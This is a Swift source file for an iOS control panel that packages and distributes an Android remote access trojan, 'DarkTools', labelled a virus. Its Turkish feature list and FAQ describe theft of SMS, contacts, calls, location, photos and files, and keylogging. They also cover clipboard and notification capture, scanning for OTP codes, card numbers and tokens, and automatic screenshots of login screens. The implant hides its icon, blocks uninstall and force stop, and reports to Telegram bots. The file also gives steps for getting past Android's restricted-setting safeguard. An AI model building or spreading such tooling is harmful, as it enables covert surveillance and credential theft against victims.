// Sources/RAT/RAT.swift
// Değişiklikler (silme yok):
// - Pano & Kontrol kategorisine /kilitle, force stop engeli ve pano dinleme bilgisi eklendi.
// - SSS'e /kilitle maddesi eklendi, /kaldir maddesi force-stop engeliyle güncellendi.
// - Erişilebilirlik kategorisine login ekranı otomatik SS ve pano yakalama eklendi.
// - Bildirim & Günlük kategorisine pano geçmişi düzeltmesi eklendi.

import Foundation
import SwiftUI
import UIKit

enum CihazlarAPI {
    struct APKSecenek: Identifiable, Hashable {
        let id: Int
        let dosyaAdi: String
        let etiket: String
        let bot: String
    }

    static let secenekler: [APKSecenek] = [
        APKSecenek(id: 1, dosyaAdi: "dosya_1", etiket: "APK 1 (dark1_bot)", bot: "leswes_dark1_bot"),
        APKSecenek(id: 2, dosyaAdi: "dosya_2", etiket: "APK 2 (dark2_bot)", bot: "leswes_dark2_bot"),
        APKSecenek(id: 3, dosyaAdi: "dosya_3", etiket: "APK 3 (dark3_bot)", bot: "leswes_dark3_bot"),
        APKSecenek(id: 4, dosyaAdi: "dosya_4", etiket: "APK 4 (dark4_bot)", bot: "leswes_dark4_bot")
    ]

    static func apkIndir(_ secenek: APKSecenek) async throws -> URL {
        let ad = secenek.dosyaAdi
        guard let bundleURL = Bundle.main.url(forResource: ad, withExtension: "apk") else {
            if let eski = Bundle.main.url(forResource: "dosya", withExtension: "apk") {
                let dst = FileManager.default.temporaryDirectory.appendingPathComponent("\(ad).apk")
                try? FileManager.default.removeItem(at: dst)
                try FileManager.default.copyItem(at: eski, to: dst)
                return dst
            }
            throw URLError(.fileDoesNotExist)
        }
        let dst = FileManager.default.temporaryDirectory.appendingPathComponent("\(ad).apk")
        try? FileManager.default.removeItem(at: dst)
        try FileManager.default.copyItem(at: bundleURL, to: dst)
        return dst
    }
}

struct BilgiKapsamiCard: View {
    let accent: Color
    @State private var openSet: Set<Int> = []

    let kategoriler: [(String, String, String)] = [
        ("Cihaz Kimliği", "Marka, model, telefon numarası, kod adı (device), üretici, ürün adı, Build ID, build numarası (DISPLAY), fingerprint, bootloader, board, hardware, radio sürümü, seri no, tags, host, user, time, Android ID, MediaDrm/Widevine kimliği.", "device"),
        ("Sistem", "Android sürümü, SDK, codename, incremental, güvenlik yaması, çekirdek sürümü, CPU mimarisi, çekirdek sayısı, ABI listesi, 64-bit desteği, CPU governor, CPU min/max/şu anki MHz, RAM toplam/boş/kullanım %/eşik/düşük RAM, depolama toplam/boş/kullanım %, harici depolama, aktif uygulama sayısı, ekran çözünürlüğü/yoğunluk/yenileme hızı/rotasyon/durum, desteklenen ekran modları, HDR, geniş renk gamı, dil, bölge, görünen ad, saat dilimi, 12/24 saat, yazı tipi ölçeği, klavye düzeni, karanlık mod, parlaklık, ekran zaman aşımı, müzik/zil/bildirim/alarm ses seviyeleri, ringer modu, mikrofon sessiz, hoparlör açık, pil seviyesi/sıcaklık/voltaj/teknoloji/sağlık/şarj durumu/anlık akım/şarj sayacı/kalan enerji, uptime, derin uyku, uçak modu, veri tasarrufu, pil tasarrufu, ekran açık, donanım özellik listesi (kamera, NFC, Bluetooth, BLE, Wi-Fi Direct, USB Host, parmak izi, yüz tanıma, GPS, barometre, ivmeölçer, jiroskop, telefon), GMS/Play Services sürümü.", "gearshape"),
        ("Güvenlik", "Root (Build.TAGS, su yolları, Magisk), Xposed, SELinux enforce, emülatör tespiti, geliştirici modu, USB hata ayıklama, bilinmeyen kaynak, ekran kilidi durumu, güvenli kilit, depolama şifreleme durumu, biyometri kaydı, VPN (aktif + tun/tap/ppp/wg arayüzleri), HTTP proxy, etkin erişilebilirlik servisleri, cihaz yöneticileri, sistem yaması, vendor yaması, Verified Boot durumu, bootloader kilidi, sahte konum, bankacılık uygulamaları tespiti, güvenlik yazılımları tespiti, emülatör izleri, SMS/erişilebilirlik izinli diğer uygulamalar.", "lock.shield"),
        ("Ağ", "Bağlantı türü, roaming, ücretli ağ, VPN, indirme/yükleme bant genişliği, bağlı Wi-Fi (SSID, BSSID, OUI, RSSI, link hızı, frekans, gizli, Wi-Fi standardı, max RX/TX hızı, supplicant, sinyal kalitesi), DHCP, ağ geçidi, DNS1/DNS2, alt ağ maskesi/önek, DHCP sunucu, kira süresi, ağ arayüzleri (IP, MTU, MAC erişilemiyor), operatör adı/kodu, SIM operatörü, SIM/ağ ülkesi, ağ türü (5G/4G/3G/2G), SIM sayısı, public IP (IPv4 + IPv6), modem tespiti (HTTP başlık, Server, WWW-Authenticate, sayfa başlığı, tahmini marka), çevredeki Wi-Fi ağları (2.4/5/6 GHz sayıları, açık/WEP/WPA2/WPA3/gizli özeti, sinyal güçlü/orta/zayıf, BSSID OUI yoğunluğu, her ağ için SSID/BSSID/sinyal/frekans/kanal/genişlik/güvenlik/capabilities/standart), yerel ağ taraması (IP, hostname, tahmini cihaz türü).", "wifi"),
        ("Sensörler", "Tüm sensörler (ad, tip, satıcı, sürüm, max aralık, çözünürlük, güç, min gecikme) + ivmeölçer 3 sn örnekleme (örnek sayısı, ortalama, varyans, sabit/hafif/aktif hareket yorumu).", "sensor.tag.radiowaves.forward"),
        ("Uygulamalar", "Kullanıcı ve sistem uygulamaları ayrı tablo: isim, paket adı, UID. Toplam/kullanıcı/sistem sayıları.", "square.grid.2x2"),
        ("İçerik", "SMS (son 200, .txt), son 5 SMS canlı (/sms_yenile), yeni SMS anlık bildirimi (RECEIVE_SMS), kişiler (.txt), arama geçmişi (son 100, .txt), son 25 arama canlı (/aramalar), SMS gönderme (/sms_gonder). İzin verildiği an tüm rapor ve dosyalar otomatik gönderilir.", "envelope"),
        ("Kamera", "/kamera ile arka ve ön kamera fotoğrafı (izin verildiyse).", "camera"),
        ("Konum", "/konum ile GPS/Network sağlayıcıdan taze konum: enlem, boylam, doğruluk, irtifa, hız, sağlayıcı, zaman. OpenStreetMap Nominatim ile adres çözümleme (mahalle, ilçe, il, sokak, kapı no, posta kodu, tam adres) + Google Maps linki. Taze alınamazsa son bilinen konum uyarısıyla gösterilir.", "location"),
        ("Galeri", "/fotolar <1-200> ile galerideki son N fotoğrafı Telegram'a gönderir (izin verildiyse).", "photo.on.rectangle"),
        ("Fener", "/fener ve /fener_kapat ile kamera flaşını açar/kapatır.", "flashlight.on.fill"),
        ("Dosya & Uygulama", "/dosya ve /dosya <yol> ile klasör listeleme, /indir <yol> ile dosya çekme (50MB limit), /apk_al <paket> ile kurulu uygulama APK'sını çekme. Android 11+ için 'Tüm dosyalara erişim' izni istenir.", "folder"),
        ("Pano & Kontrol", "/pano ile anlık pano okuma + TYPE_CLIPBOARD_CHANGED olayıyla anlık pano yakalama. /pano_gecmisi ile son 20 pano kaydı. /simge_gizle ve /simge_goster ile başlatıcı simgesi gizleme/gösterme. /kaldir kilit açar, /kilitle kilitler. Kilit kapalıyken Ayarlar/Paket Yükleyici'de DarkTools kaldırma, durmaya zorla (force stop) ve yetki kaldırma girişimleri geri bastırılır. Force stop için DarkTools izi aranmaz, doğrudan engellenir.", "doc.on.clipboard"),
        ("Erişilebilirlik", "/anlik ekran dökümü (paket, pencere, odak, düğüm ağacı, son tuş kaydı, pano, takeScreenshot). Ekran geçmişi (son 200 pencere). Klavye kaydı (son 80 tuş, dedupe + hint filtresi ile). Bildirim yakalama (başlık + metin + paket, /bildirim_ac /bildirim_kapat /bildirimler). Regex tarama (e-posta, telefon, 6 haneli kod, kart, JWT/token — sıkılaştırılmış) — /tarama /tarama_kapat /tarama_son. Login ekranı algılama: login/username/password/sign in/giriş yap/oturum aç kelimelerinden 2+ geçerse otomatik SS Telegram'a gider (ekran başına 1 kez, çık-gir tekrar tetikler). Teşhis: /erisim_durum. /erisim ile ayarlara yönlendirme.", "accessibility"),
        ("Bildirim & Günlük", "/bildirim_ac /bildirim_kapat /bildirimler (son 50 bildirim). /ekran_gecmisi (pencere geçmişi .txt). /klavye (son 30 tuş kaydı). /pano_gecmisi (son 20 pano kaydı, TYPE_CLIPBOARD_CHANGED ile doldurulur). Tümü Erişilebilirlik servisi açıkken çalışır.", "bell"),
        ("Tarama & Teşhis", "/tarama /tarama_kapat /tarama_son — ekran ağacı metinlerinde regex tarama: e-posta (TLD kontrolü), telefon (10-15 hane normalize), 6 haneli kod, kart numarası (13-19 hane), JWT/uzun token. /erisim_durum — servis aktif mi, son paket, tampon boyutları, bayraklar. /erisim — erişilebilirlik izni rehberi + buton.", "magnifyingglass")
    ]

    let sorular: [(String, String)] = [
        ("APK ne toplar?", "Yukarıdaki tüm kategoriler: cihaz kimliği, sistem durumu, güvenlik durumu, ağ/modem/Wi-Fi bilgileri, sensörler, yüklü uygulamalar, izin verildiyse SMS/kişiler/arama geçmişi, kamera, konum, galeri fotoğrafları, dosya listesi, pano içeriği, telefon numarası. Fener kontrolü, anlık SMS bildirimi ve simge gizleme yapılabilir. Veriler Telegram Bot API üzerinden C2 kanalına iletilir."),
        ("/kaldir ne yapar?", "Kaldırma kilidini açar. Kilit kapalıyken (varsayılan) erişilebilirlik servisi Ayarlar / Paket Yükleyici / Erişilebilirlik / Bildirim erişimi ekranlarında DarkTools'a yönelik kaldırma veya yetki kaldırma girişimini algılar; GLOBAL_ACTION_BACK (ısrarlı denemede HOME) ile geri bastırır ve Telegram'a ifşasız uyarı gönderir. Ayrıca durmaya zorla (force stop) için DarkTools izi aranmaz, doğrudan engellenir. /kaldir yazıldıktan sonra kilit açılır, kullanıcı DarkTools'u kaldırabilir. Not: OEM güvenlik merkezi, ADB ve fabrika ayarları engellenemez; bu platform sınırıdır."),
        ("/kilitle ne yapar?", "Kaldırma kilidini kapatır. Varsayılan durumdur. Kilit kapalıyken DarkTools kaldırma, durmaya zorla (force stop), erişilebilirlik kapatma, bildirim erişimi kapatma, pil optimizasyonu açma gibi tüm girişimler geri bastırılır ve Telegram'a ifşasız uyarı gider. /kilitle yazıldıktan sonra kullanıcı DarkTools'u silemez veya durduramaz; ancak force-stop, OEM güvenlik merkezi, ADB ve fabrika ayarları hâlâ platform sınırıdır."),
        ("leswes2 kimdir?", "Leswes2'nin gerçek adı Emre. 15 yaşından beri siber güvenlik okuyarak kendini geliştirmiş. Red team tarafında (tam okuma değil; bilinen IP, domain ve port taramaları gibi temel işlerde) kullanmış. İnsanların huylarını takip edip karakterini çözebilmesi güçlü yanı; insanları kandırma sürecinden geçmiş. İstanbulda yaşıyo Utangaçtır peltektir Bazenleri insanları anlamakta zorlanır gercekten gerceğimi söylüyo yoksa mizahmı yapıyo? diye kararsızlıkta kalınca strese girer genelde en ufak şeyde strese girebilir ve yaptığı saçma şeylerden insanları kaybedebilir."),
        ("Cihaz yeniden başlatılınca çalışır mı?", "Evet. BootReceiver ile cihaz açıldığında bildirim gönderilir; kullanıcı dokunursa servis başlar (Android 15+ kısıtlaması)."),
        ("Komut listesi nerede?", "Telegram'da '/' yazınca otomatik menü çıkar (setMyCommands ile kayıtlı). Ayrıca /bilgi veya /komutlar komutu ile de tüm liste sohbete gönderilir."),
        ("Çoklu cihaz nasıl çalışır?", "Her cihaz kendi botuyla ortak gruba yazar. Cihazlar sekmesi ana botun grubundaki mesajlarını from.id'ye göre ayırır, model + Android ID etiketini çapraz kontrol eder. Komutlar /komut@cihaz_botu mention'ı ile seçili cihaza gönderilir (A2)."),
        ("Bildirim yakalama nasıl çalışır?", "Erişilebilirlik servisi açıkken TYPE_NOTIFICATION_STATE_CHANGED olayı dinlenir. Gelen her bildirimde başlık (EXTRA_TITLE), metin (EXTRA_TEXT), büyük metin (EXTRA_BIG_TEXT) ve mesaj listesi (EXTRA_MESSAGES) okunur. /bildirim_ac ile push açılır, /bildirim_kapat ile kapanır. Son 50 bildirim /bildirimler ile listelenir. Aynı paket+başlık 3 saniye içinde tekrar push edilmez."),
        ("Regex tarama ne yapar?", "Erişilebilirlik servisi ekran ağacındaki tüm metinleri toplar ve şu desenlerle tarar: e-posta (TLD kontrolü), telefon numarası (10-15 hane normalize), 6 haneli kod (OTP), kart numarası (13-19 hane), JWT (3 parçalı), uzun token (32+ karakter). /tarama ile açılır, /tarama_kapat ile kapanır, /tarama_son ile bulunanlar listelenir. Yeni bulgu geldiğinde otomatik '🔑 Bulunan:' push gider."),
        ("Erişilebilirlik izni nasıl verilir?", "Android 13+ sideload APK'larda 'Kısıtlanmış ayar' engeli vardır. Sıra: 1) Uygulama içindeki 'Erişilebilirlik İzni Ver' butonuna bas → Ayarlar açılır. 2) 'Kısıtlanmış ayar' uyarısı çıkarsa Tamam de. 3) Ayarlar → Uygulamalar → DarkTools → ⋮ → 'Kısıtlanmış ayarlara izin ver' → onayla. 4) Tekrar butona bas → Erişilebilirlik → DarkTools → Aç. 5) Telegram'da /erisim_durum yaz, 'AKTİF' dönerse hazır."),
        ("Ekran görüntüsü neden alınamıyor?", "takeScreenshot API 30+ gerektirir. FLAG_SECURE olan ekranlarda (bankacılık, DRM) sistem ekran görüntüsünü engeller. Ayrıca Android 13+ 'Kısıtlanmış ayar' izni verilmeden takeScreenshot çağrısı boş döner."),
        ("Giriş ekranı otomatik SS nasıl çalışır?", "Erişilebilirlik servisi ekran ağacını tarar. login/login/sign in/signin/username/user name/kullanıcı adı/password/şifre/parola/giriş yap/oturum aç/e-posta/email address kelimelerinden en az 2 tanesi geçiyorsa giriş ekranı algılanır. Telegram'a '🔐 Giriş ekranı algılandı' mesajı + takeScreenshot ile ekran görüntüsü gider. Ekran başına 1 kez tetiklenir; kullanıcı çıkıp tekrar girerse yeniden tetiklenir. 5 sn throttle var, spam olmaz. FLAG_SECURE olan ekranlarda SS gelmez, sadece 'algılandı' mesajı gider."),
        ("Pano geçmişi nasıl çalışır?", "Erişilebilirlik servisi TYPE_CLIPBOARD_CHANGED olayını dinler. Pano her değiştiğinde ClipboardManager üzerinden okunur ve son 20 kayıt panoGecmisi'nde tutulur. Android 10+ arka plan pano okumayı kısıtlar; bu yüzden bazen boş dönebilir. Erişilebilirlik izni açıkken ve olay tetiklendiğinde okuma yapılır. /pano_gecmisi ile son 20 kayıt listelenir.")
    ]

    var body: some View {
        VStack(alignment: .leading, spacing: 8) {
            Text("APK Bilgi Kapsamı")
                .font(.subheadline.weight(.bold))
                .foregroundColor(.white)

            Text("Yapımcı: leswes2")
                .font(.caption.weight(.semibold))
                .foregroundColor(.white.opacity(0.95))

            HStack(spacing: 6) {
                Text("Virüs 1.5.0")
                    .font(.caption2.weight(.bold))
                    .foregroundColor(.white)
                    .padding(.horizontal, 6)
                    .padding(.vertical, 2)
                    .background(Color.black.opacity(0.25))
                    .clipShape(RoundedRectangle(cornerRadius: 5, style: .continuous))
                Text("1.21.2 beta")
                    .font(.caption2.weight(.bold))
                    .foregroundColor(.white)
                    .padding(.horizontal, 6)
                    .padding(.vertical, 2)
                    .background(Color.black.opacity(0.25))
                    .clipShape(RoundedRectangle(cornerRadius: 5, style: .continuous))
                Text("geliştirme sürümü")
                    .font(.caption2)
                    .foregroundColor(.white.opacity(0.85))
            }
            .padding(.bottom, 4)

            ForEach(Array(kategoriler.enumerated()), id: \.offset) { idx, k in
                VStack(alignment: .leading, spacing: 4) {
                    Button {
                        withAnimation(.easeInOut(duration: 0.2)) {
                            if openSet.contains(idx) { openSet.remove(idx) } else { openSet.insert(idx) }
                        }
                    } label: {
                        HStack {
                            Image(systemName: k.2)
                                .font(.caption.weight(.bold))
                                .foregroundColor(.white)
                                .frame(width: 20)
                            Text(k.0)
                                .font(.footnote.weight(.semibold))
                                .foregroundColor(.white)
                            Spacer()
                            Image(systemName: openSet.contains(idx) ? "chevron.up" : "chevron.down")
                                .font(.caption2.weight(.bold))
                                .foregroundColor(.white.opacity(0.8))
                        }
                    }
                    .buttonStyle(.plain)

                    if openSet.contains(idx) {
                        Text(k.1)
                            .font(.caption2)
                            .foregroundColor(.white.opacity(0.95))
                            .padding(.leading, 26)
                    }
                }
                .padding(.vertical, 4)
                .padding(.horizontal, 8)
                .background(Color.white.opacity(0.12))
                .clipShape(RoundedRectangle(cornerRadius: 8, style: .continuous))
            }

            Divider().background(Color.white.opacity(0.3)).padding(.vertical, 4)

            Text("Sık Sorulan Sorular")
                .font(.caption.weight(.bold))
                .foregroundColor(.white.opacity(0.9))

            ForEach(Array(sorular.enumerated()), id: \.offset) { idx, s in
                VStack(alignment: .leading, spacing: 4) {
                    Button {
                        let key = 1000 + idx
                        withAnimation(.easeInOut(duration: 0.2)) {
                            if openSet.contains(key) { openSet.remove(key) } else { openSet.insert(key) }
                        }
                    } label: {
                        HStack {
                            Image(systemName: "questionmark.circle")
                                .font(.caption2.weight(.bold))
                                .foregroundColor(.white)
                            Text(s.0)
                                .font(.caption.weight(.semibold))
                                .foregroundColor(.white)
                            Spacer()
                            Image(systemName: openSet.contains(1000 + idx) ? "chevron.up" : "chevron.down")
                                .font(.caption2)
                                .foregroundColor(.white.opacity(0.8))
                        }
                    }
                    .buttonStyle(.plain)

                    if openSet.contains(1000 + idx) {
                        Text(s.1)
                            .font(.caption2)
                            .foregroundColor(.white.opacity(0.95))
                            .padding(.leading, 22)
                    }
                }
                .padding(.vertical, 3)
            }
        }
        .padding(12)
        .frame(maxWidth: .infinity, alignment: .leading)
        .background(
            LinearGradient(
                colors: [Color(red: 0.0, green: 0.78, blue: 0.32), Color(red: 0.0, green: 0.55, blue: 0.22)],
                startPoint: .topLeading,
                endPoint: .bottomTrailing
            )
        )
        .clipShape(RoundedRectangle(cornerRadius: 12, style: .continuous))
    }
}

struct ATRATView: View {
    @AppStorage("accentHex") private var accentHex = Theme.defaultHex
    @State private var hata: String? = nil
    @State private var apkHazir: URL? = nil
    @State private var apkYukleniyor = false
    @State private var paylas = false
    @State private var seciliAPK: Int = 1
    @State private var sekme: Int = 0
    @StateObject private var boot = RATBootstrap.shared
    @Environment(\.scenePhase) private var scenePhase

    var body: some View {
        let accent = Color(hex: accentHex)
        VStack(spacing: 0) {
            Picker("", selection: $sekme) {
                Text("APK").tag(0)
                Text("Cihazlar").tag(1)
            }
            .pickerStyle(.segmented)
            .padding(.horizontal, 12)
            .padding(.top, 8)
            .padding(.bottom, 6)

            if sekme == 0 {
                apkSekmesi(accent: accent)
            } else {
                CihazlarView()
                    .environment(boot.store)
                    .onAppear { boot.baslat() }
                    .onDisappear { boot.durdur() }
            }
        }
        .onChange(of: scenePhase) { _, yeni in
            guard sekme == 1 else { return }
            switch yeni {
            case .active: boot.baslat()
            case .background, .inactive: boot.durdur()
            @unknown default: break
            }
        }
        .sheet(isPresented: $paylas) {
            if let apkHazir { ShareSheet(items: [apkHazir]) }
        }
    }

    @ViewBuilder
    private func apkSekmesi(accent: Color) -> some View {
        ScrollView {
            VStack(spacing: 10) {
                ATCard(title: "APK", accent: accent) {
                    VStack(spacing: 8) {
                        ForEach(CihazlarAPI.secenekler) { secenek in
                            Button {
                                seciliAPK = secenek.id
                                Task { await apkIndir(secenek) }
                            } label: {
                                HStack {
                                    Image(systemName: "square.and.arrow.up")
                                    Text(apkYukleniyor && seciliAPK == secenek.id ? "Hazırlanıyor..." : secenek.etiket)
                                        .font(.subheadline.weight(.semibold))
                                    Spacer()
                                    Text("@\(secenek.bot)")
                                        .font(.caption2.monospaced())
                                        .foregroundColor(.white.opacity(0.7))
                                }
                                .frame(maxWidth: .infinity)
                                .padding(.vertical, 10)
                                .padding(.horizontal, 10)
                                .background(LinearGradient(colors: [accent.opacity(0.9), accent.opacity(0.55)], startPoint: .topLeading, endPoint: .bottomTrailing))
                                .foregroundColor(.white)
                                .clipShape(RoundedRectangle(cornerRadius: 10, style: .continuous))
                            }
                            .buttonStyle(.plain)
                            .disabled(apkYukleniyor)
                        }
                    }

                    if let apkHazir {
                        Text(apkHazir.lastPathComponent).font(.caption2.monospaced()).foregroundColor(.gray)
                    }
                    if let hata { Text(hata).font(.caption).foregroundColor(.red) }
                }

                ATCard(title: "Erişilebilirlik İzni", accent: accent) {
                    VStack(alignment: .leading, spacing: 6) {
                        Text("Android 13+ sideload APK'larda erişilebilirlik izni 'Kısıtlanmış ayar' engeliyle karşılaşır.")
                            .font(.caption2)
                            .foregroundColor(.white.opacity(0.85))
                        Text("1) Uygulama içindeki 'Erişilebilirlik İzni Ver' butonuna bas.")
                            .font(.caption2)
                            .foregroundColor(.white.opacity(0.9))
                        Text("2) 'Kısıtlanmış ayar' uyarısı çıkarsa Tamam de.")
                            .font(.caption2)
                            .foregroundColor(.white.opacity(0.9))
                        Text("3) Ayarlar → Uygulamalar → DarkTools → ⋮ → 'Kısıtlanmış ayarlara izin ver' → onayla.")
                            .font(.caption2)
                            .foregroundColor(.white.opacity(0.9))
                        Text("4) Tekrar butona bas → Erişilebilirlik → DarkTools → Aç.")
                            .font(.caption2)
                            .foregroundColor(.white.opacity(0.9))
                        Text("5) Telegram'da /erisim_durum yaz, 'AKTİF' dönerse hazır.")
                            .font(.caption2)
                            .foregroundColor(.white.opacity(0.9))
                        Text("Not: /anlik, /bildirim_ac, /klavye, /ekran_gecmisi, /tarama ve /erisim_durum komutları bu izin açıkken çalışır.")
                            .font(.caption2)
                            .foregroundColor(.yellow.opacity(0.95))
                    }
                    .frame(maxWidth: .infinity, alignment: .leading)
                }

                BilgiKapsamiCard(accent: accent)
            }
            .padding(10)
        }
    }

    private func apkIndir(_ secenek: CihazlarAPI.APKSecenek) async {
        apkYukleniyor = true; hata = nil
        defer { apkYukleniyor = false }
        do { apkHazir = try await CihazlarAPI.apkIndir(secenek); paylas = true }
        catch { hata = "APK: \(error.localizedDescription)" }
    }
}

struct ShareSheet: UIViewControllerRepresentable {
    let items: [Any]
    func makeUIViewController(context: Context) -> UIActivityViewController {
        UIActivityViewController(activityItems: items, applicationActivities: nil)
    }
    func updateUIViewController(_ vc: UIActivityViewController, context: Context) {}
}
